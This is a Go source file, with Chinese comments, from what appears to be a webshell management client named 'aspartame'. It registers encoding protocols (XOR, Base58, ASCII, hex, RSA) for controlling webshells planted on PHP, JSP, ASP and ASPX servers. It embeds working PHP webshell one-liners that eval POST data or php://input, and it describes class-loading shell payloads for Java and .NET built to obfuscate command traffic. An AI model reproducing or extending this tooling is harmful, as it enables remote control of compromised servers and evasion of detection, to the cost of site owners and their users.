package encryptor

import (
	"aspartame/internal/engine/connection"
)

// 本文件按语言注册协议清单（对等 Java 的 PhpEncryptors/JspEncryptors/AspEncryptors/
// AspxEncryptors/AsmxEncryptors/OtherEncryptors + CustomEncryptors 的注册表协议）。

// ---- PHP ----

// phpCodec 承载 PHP/ASP 静态壳的双向协议：请求编码、响应解码。
type phpCodec struct{ name string }

func (c phpCodec) Encode(data string, opts Options) (string, *State, error) {
	switch c.name {
	case "ascii":
		return asciiEncode(data), nil, nil
	case "base58":
		return phpBase58Encode(data), nil, nil
	case "xor":
		// 与生成器 phpXOR / xorKeyB64 一致：密码按 ISO-8859-1 取字节，
		// 非 ASCII 密码也不会和壳里嵌入的密钥字节错位。
		key := jspXorKey(opts.Password)
		// 密码随 State 交给解码侧（不用包级可变状态，§8.4）
		return xorBase64Encode(data, key), &State{IV: []byte(key)}, nil
	default:
		return data, nil, nil
	}
}

func (c phpCodec) Decode(data string, st *State) (string, error) {
	switch c.name {
	case "ascii":
		s, _ := asciiDecode(data)
		return s, nil
	case "base58":
		s, _ := phpBase58Decode(data)
		return s, nil
	case "xor":
		key := "Aspartame"
		if st != nil && len(st.IV) > 0 {
			key = string(st.IV)
		}
		s, _ := xorBase64Decode(data, key)
		return s, nil
	default:
		return data, nil
	}
}

func registerPHP(r *Registry) {
	// EVAL：传统密码 eval，body = password=<PHP 源码>（服务端 @eval($_POST[password])）
	r.register(&Config{
		Name:             "EVAL",
		Description:      "密码 eval：body = password=<PHP 代码>（服务端 @eval($_POST[password])）",
		Language:         "php",
		RequestEncoding:  "none",
		ResponseDecoding: "none",
		ConnectionType:   connection.FormPost,
		ClientCode: "<?php\n" +
			"@error_reporting(0);\n" +
			"@eval($_POST['aspartame']);\n",
	}, phpCodec{"none"}, false)

	// INPUT_EVAL：body 直传 PHP 源码（服务端 eval(php://input)）
	r.register(&Config{
		Name:             "INPUT_EVAL",
		Description:      "直传 PHP body（服务端 eval(php://input)）",
		Language:         "php",
		RequestEncoding:  "none",
		ResponseDecoding: "none",
		ConnectionType:   connection.RawPost,
		ClientCode: "<?php\n" +
			"@error_reporting(0);\n" +
			"$input = @file_get_contents('php://input');\n" +
			"if (!empty($input)) {\n" +
			"    @eval($input);\n" +
			"}\n",
	}, phpCodec{"none"}, false)

	// ASCII：body = 每字节 3 位十进制；响应同样 ASCII 编码
	r.register(&Config{
		Name:             "ASCII",
		Description:      "ASCII 编码：body = ASCII(PHP 代码)，服务端解码后 eval，响应同样编码",
		Language:         "php",
		RequestEncoding:  "ascii",
		ResponseDecoding: "ascii",
		ConnectionType:   connection.RawPost,
	}, phpCodec{"ascii"}, false)

	// Base58：打乱字符集 + 64 字节分块（PHP 版与 C# 版字符集不同！）
	r.register(&Config{
		Name:             "Base58",
		Description:      "Base58 双向编码（打乱字符集 + 分块）：请求/响应均走 Base58",
		Language:         "php",
		RequestEncoding:  "base58",
		ResponseDecoding: "base58",
		ConnectionType:   connection.RawPost,
	}, phpCodec{"base58"}, false)

	// XOR：body = Base64(XOR(PHP 代码, password))，响应同样加密
	r.register(&Config{
		Name:             "XOR",
		Description:      "XOR 加密（需密码）：请求/响应均 Base64(XOR(...))",
		Language:         "php",
		RequestEncoding:  "xor",
		ResponseDecoding: "xor",
		ConnectionType:   connection.RawPost,
	}, phpCodec{"xor"}, false)

	// rot13 / HEX / Base64：PHP 侧存在配置（rot13 是 EncryptorService 的旧 switch 分支）
	r.register(&Config{
		Name:             "rot13",
		Description:      "ROT13 编码（自反）",
		Language:         "php",
		RequestEncoding:  "rot13",
		ResponseDecoding: "rot13",
		ConnectionType:   connection.RawPost,
	}, globalCodec("rot13"), false)
	r.register(&Config{
		Name:             "HEX",
		Description:      "HEX 编码（每字节 2 位十六进制）",
		Language:         "php",
		RequestEncoding:  "hex",
		ResponseDecoding: "hex",
		ConnectionType:   connection.RawPost,
	}, globalCodec("hex"), false)
	r.register(&Config{
		Name:             "Base64",
		Description:      "Base64 编码",
		Language:         "php",
		RequestEncoding:  "base64",
		ResponseDecoding: "base64",
		ConnectionType:   connection.RawPost,
	}, globalCodec("base64"), false)
}

// ---- JSP ----

func registerJSP(r *Registry) {
	// JSP 静态协议：body 是 ASEX 薄容器（u32 clsLen|cls|args，引擎类已剥离），
	// 生成器产出的 EVAL/Base58/ASCII/XOR 壳只做"（可选解码）→ defineClass → 执行"。
	// JSPX 建卡归一为 JSP，运行时继续复用这里的编解码器。
	r.register(&Config{
		Name:             "EVAL",
		Description:      "JSP EVAL：body = 原始 ASEX 薄容器，壳内加载引擎执行",
		Language:         "jsp",
		RequestEncoding:  "eval",
		ResponseDecoding: "none",
		ConnectionType:   connection.RawPost,
	}, jspEvalCodec{}, false)
	r.register(&Config{
		Name:             "Base58",
		Description:      "JSP Base58：body = Base58(ASEX 薄容器)，响应同样 Base58 编码",
		Language:         "jsp",
		RequestEncoding:  "base58",
		ResponseDecoding: "base58",
		ConnectionType:   connection.RawPost,
	}, jspBase58Codec{}, false)
	r.register(&Config{
		Name:             "ASCII",
		Description:      "JSP ASCII：body = ASCII(ASEX 薄容器)，响应同样 ASCII 编码",
		Language:         "jsp",
		RequestEncoding:  "ascii",
		ResponseDecoding: "ascii",
		ConnectionType:   connection.RawPost,
	}, jspAsciiCodec{}, false)
	r.register(&Config{
		Name:             "XOR",
		Description:      "JSP XOR：请求/响应均为 Base64(XOR(ASEX 薄容器, password))",
		Language:         "jsp",
		RequestEncoding:  "xor",
		ResponseDecoding: "xor",
		ConnectionType:   connection.RawPost,
	}, jspXorCodec{}, false)
	// 旧卡片可能把 JSP EVAL 存成 none_eval：只注册编解码别名，不进协议列表。
	r.registerCodecAlias("jsp", "none_eval", jspEvalCodec{})

	// 预编译执行器池（目标端零编译）：表单 e/p，响应明文。
	// 生成矩阵里 JSP 已不提供 Exec（只留给 JSPX），保留注册用于兼容已部署的旧 Exec 壳。
	r.register(&Config{
		Name:             "JSP_EXEC",
		Description:      "JSP Exec：预编译引擎+op 类下发，目标端零编译",
		Language:         "jsp",
		RequestEncoding:  "exec",
		ResponseDecoding: "none",
		ConnectionType:   connection.RawPost,
	}, &jspExecCodec{}, false)
	// JSPX 与 JSP 同协议（FamilyLang 归一后共用编解码器）。
	r.register(&Config{
		Name:             "JSP_EXEC",
		Description:      "JSPX Exec：预编译引擎+op 类下发，目标端零编译",
		Language:         "jspx",
		RequestEncoding:  "exec",
		ResponseDecoding: "none",
		ConnectionType:   connection.RawPost,
	}, &jspExecCodec{}, false)
	// 兼容卡片里可能存成显示名 "Exec" 的情况（不进入语言选项列表）。
	r.registerCodecAlias("jsp", "Exec", &jspExecCodec{})
	r.registerCodecAlias("jspx", "Exec", &jspExecCodec{})
	r.registerGlobalCodec("Exec", &jspExecCodec{})

	// RSA：JSP 版字节兼容（OAEP-SHA256 + MGF1-SHA1，见 rsa.go 顶部说明）
	registerRSA(r, "jsp", connection.RawPost)
}

// jspXorKey 与生成器 jspEncodedShell 嵌入的密钥字节一致：
// 按 Java ISO-8859-1 取字节（>255 的码点按 '?'），而不是 UTF-8。
func jspXorKey(password string) string {
	if password == "" {
		password = "Aspartame"
	}
	buf := make([]byte, 0, len(password))
	for _, r := range password {
		if r > 0xFF {
			buf = append(buf, '?')
		} else {
			buf = append(buf, byte(r))
		}
	}
	return string(buf)
}

// ---- ASP ----

func registerASP(r *Registry) {
	// ASP 的静态编码协议与生成器 templates/asp/asp-*-shell.asp.tmpl 一一对应：
	// 客户端编码请求，壳内解码后 Execute；响应由壳按同一算法编码，客户端解码。
	r.register(&Config{
		Name:             "EVAL",
		Description:      "直传 VBScript body（服务端 Execute）",
		Language:         "asp",
		RequestEncoding:  "none",
		ResponseDecoding: "none",
		ConnectionType:   connection.RawPost,
	}, identityCodec{}, false)

	// Base64 已从生成矩阵下架（generator.supportedEncrypts 不再包含，
	// 生成器与建卡下拉都以生成矩阵为准）；此处保留注册仅为兼容已部署的
	// ASP Base64 壳卡片的连接，不再作为新壳的可选协议。
	r.register(&Config{
		Name:             "Base64",
		Description:      "Base64 编码：body = Base64(VBScript)，服务端解码执行，响应同样编码",
		Language:         "asp",
		RequestEncoding:  "base64",
		ResponseDecoding: "base64",
		ConnectionType:   connection.RawPost,
	}, globalCodec("base64"), false)

	for _, item := range []struct {
		name, kind, desc string
	}{
		{"Base58", "base58", "Base58 编码（打乱字符集 + 64 字节分块）：请求/响应双向"},
		{"ASCII", "ascii", "ASCII 编码（每字节 3 位十进制）：请求/响应双向"},
		{"XOR", "xor", "XOR 加密：请求/响应均 Base64(XOR(VBScript, password))"},
	} {
		r.register(&Config{
			Name:             item.name,
			Description:      item.desc,
			Language:         "asp",
			RequestEncoding:  item.kind,
			ResponseDecoding: item.kind,
			ConnectionType:   connection.RawPost,
		}, phpCodec{item.kind}, false)
	}

	registerRSA(r, "asp", connection.RawPost)
}

// ---- ASPX / ASHX / ASMX ----
//
// 旧 C# 源码编译模式已下线；静态模式改为 ASEX 外层编码：
// 请求 p = 外层编码(hex 装甲 ASEX)，壳内解码后交给 Ae，响应反向编码。
// EVAL（无参 body 容器）是 .NET 唯一的执行器池入口，目标端零编译；
// 这里补 EVAL 和静态外层编码。

func registerASPX(r *Registry) { registerDotNetStatics(r, "aspx") }

func registerASHX(r *Registry) { registerDotNetStatics(r, "ashx") }

func registerASMX(r *Registry) { registerDotNetStatics(r, "asmx") }

func registerDotNetStatics(r *Registry, lang string) {
	r.register(&Config{
		Name:             "EVAL",
		Description:      ".NET EVAL：无参 body 容器（base64 ASEX+DLL），目标端零编译",
		Language:         lang,
		RequestEncoding:  "body",
		ResponseDecoding: "none",
		ConnectionType:   connection.RawPost,
	}, &dotnetBodyCodec{}, false)
	for _, item := range []struct {
		name, kind, desc string
	}{
		{"Base58", "base58", ".NET Base58：请求 p/响应均 Base58(hex 装甲 ASEX)"},
		{"ASCII", "ascii", ".NET ASCII：请求 p/响应均三位十进制(hex 装甲 ASEX)"},
		{"XOR", "xor", ".NET XOR：请求 p/响应均 Base64(XOR(hex 装甲 ASEX, password))"},
	} {
		r.register(&Config{
			Name:             item.name,
			Description:      item.desc,
			Language:         lang,
			RequestEncoding:  "exec",
			ResponseDecoding: item.kind,
			ConnectionType:   connection.RawPost,
		}, dotnetStaticCodec{language: lang, kind: item.kind}, false)
	}
}

// ---- Other（自定义协议：对等 CustomEncryptors.register）----

func registerOther(r *Registry) {
	// "other" 语言在 Java 里只有 Custom 一个协议（OtherEncryptors）。
	r.register(&Config{
		Name:             "Custom",
		Description:      "自定义协议模板（原样透传）",
		Language:         "other",
		RequestEncoding:  "custom",
		ResponseDecoding: "custom",
		ConnectionType:   connection.RawPost,
		ClientCode:       "// 在此添加自定义aspartame代码",
	}, identityCodec{}, false)

	// 另外把 Java CustomEncryptors 里那几个"示例协议"注册成全局编解码器：
	// 它们不进语言下拉列表（与 Java 一致），但卡片里若写了这些名字也能真的编码/解码。
	r.registerGlobalCodec("URL", urlCodec{})
	r.registerGlobalCodec("Caesar3", caesarCodec{})
	r.registerGlobalCodec("Reverse", reverseCodec{})
	r.registerGlobalCodec("SwapCase", swapCaseCodec{})
}

// globalCodec 返回"与语言无关"的通用编解码器（Base64/HEX/ROT13 等，各语言的语义相同）。
func globalCodec(kind string) codec {
	switch kind {
	case "base64":
		return base64Codec{}
	case "hex":
		return hexCodec{}
	case "rot13":
		return rot13Codec{}
	case "xor":
		return xorCodec{}
	default:
		return identityCodec{}
	}
}

// csCodec 是 ASPX/ASMX/ASHX 的 C# 源码级编码（与 CsSourceEncoder + decodeBodyFragment 对称）。
type csCodec struct{ encoding string }

func (c csCodec) Encode(data string, _ Options) (string, *State, error) {
	return EncodeCSSource(data, c.encoding), nil, nil
}

// Decode：C# 编译执行型的响应是明文（服务端直接 Response.Write），不解码。
func (c csCodec) Decode(data string, _ *State) (string, error) { return data, nil }

// ---- 通用编码器实现 ----

type base64Codec struct{}

func (base64Codec) Encode(data string, _ Options) (string, *State, error) {
	return base64Encode(data), nil, nil
}
func (base64Codec) Decode(data string, _ *State) (string, error) {
	s, _ := base64Decode(data)
	return s, nil
}

type hexCodec struct{}

func (hexCodec) Encode(data string, _ Options) (string, *State, error) {
	return hexEncode(data), nil, nil
}
func (hexCodec) Decode(data string, _ *State) (string, error) {
	s, _ := hexDecode(data)
	return s, nil
}

type rot13Codec struct{}

func (rot13Codec) Encode(data string, _ Options) (string, *State, error) {
	return rot13(data), nil, nil
}
func (rot13Codec) Decode(data string, _ *State) (string, error) { return rot13(data), nil }

// xorCodec 是"通用 XOR"（PHP 用 xorBase64；这里保留供 other 语言使用）。
type xorCodec struct{}

func (xorCodec) Encode(data string, opts Options) (string, *State, error) {
	pwd := opts.Password
	if pwd == "" {
		pwd = "Aspartame"
	}
	return base64Encode(string(xorBytes([]byte(data), pwd))), &State{IV: []byte(pwd)}, nil
}
func (xorCodec) Decode(data string, st *State) (string, error) {
	pwd := "Aspartame"
	if st != nil && len(st.IV) > 0 {
		pwd = string(st.IV)
	}
	s, _ := base64Decode(data)
	return string(xorBytes([]byte(s), pwd)), nil
}

// ---- Other 语言的示例协议 ----

type urlCodec struct{}

func (urlCodec) Encode(data string, _ Options) (string, *State, error) {
	return urlEncode(data), nil, nil
}
func (urlCodec) Decode(data string, _ *State) (string, error) { return urlDecode(data), nil }

type caesarCodec struct{}

func (caesarCodec) Encode(data string, _ Options) (string, *State, error) {
	return caesar(data, 3), nil, nil
}
func (caesarCodec) Decode(data string, _ *State) (string, error) { return caesar(data, 23), nil }

type reverseCodec struct{}

func (reverseCodec) Encode(data string, _ Options) (string, *State, error) {
	return reverse(data), nil, nil
}
func (reverseCodec) Decode(data string, _ *State) (string, error) { return reverse(data), nil }

type swapCaseCodec struct{}

func (swapCaseCodec) Encode(data string, _ Options) (string, *State, error) {
	return swapCase(data), nil, nil
}
func (swapCaseCodec) Decode(data string, _ *State) (string, error) { return swapCase(data), nil }
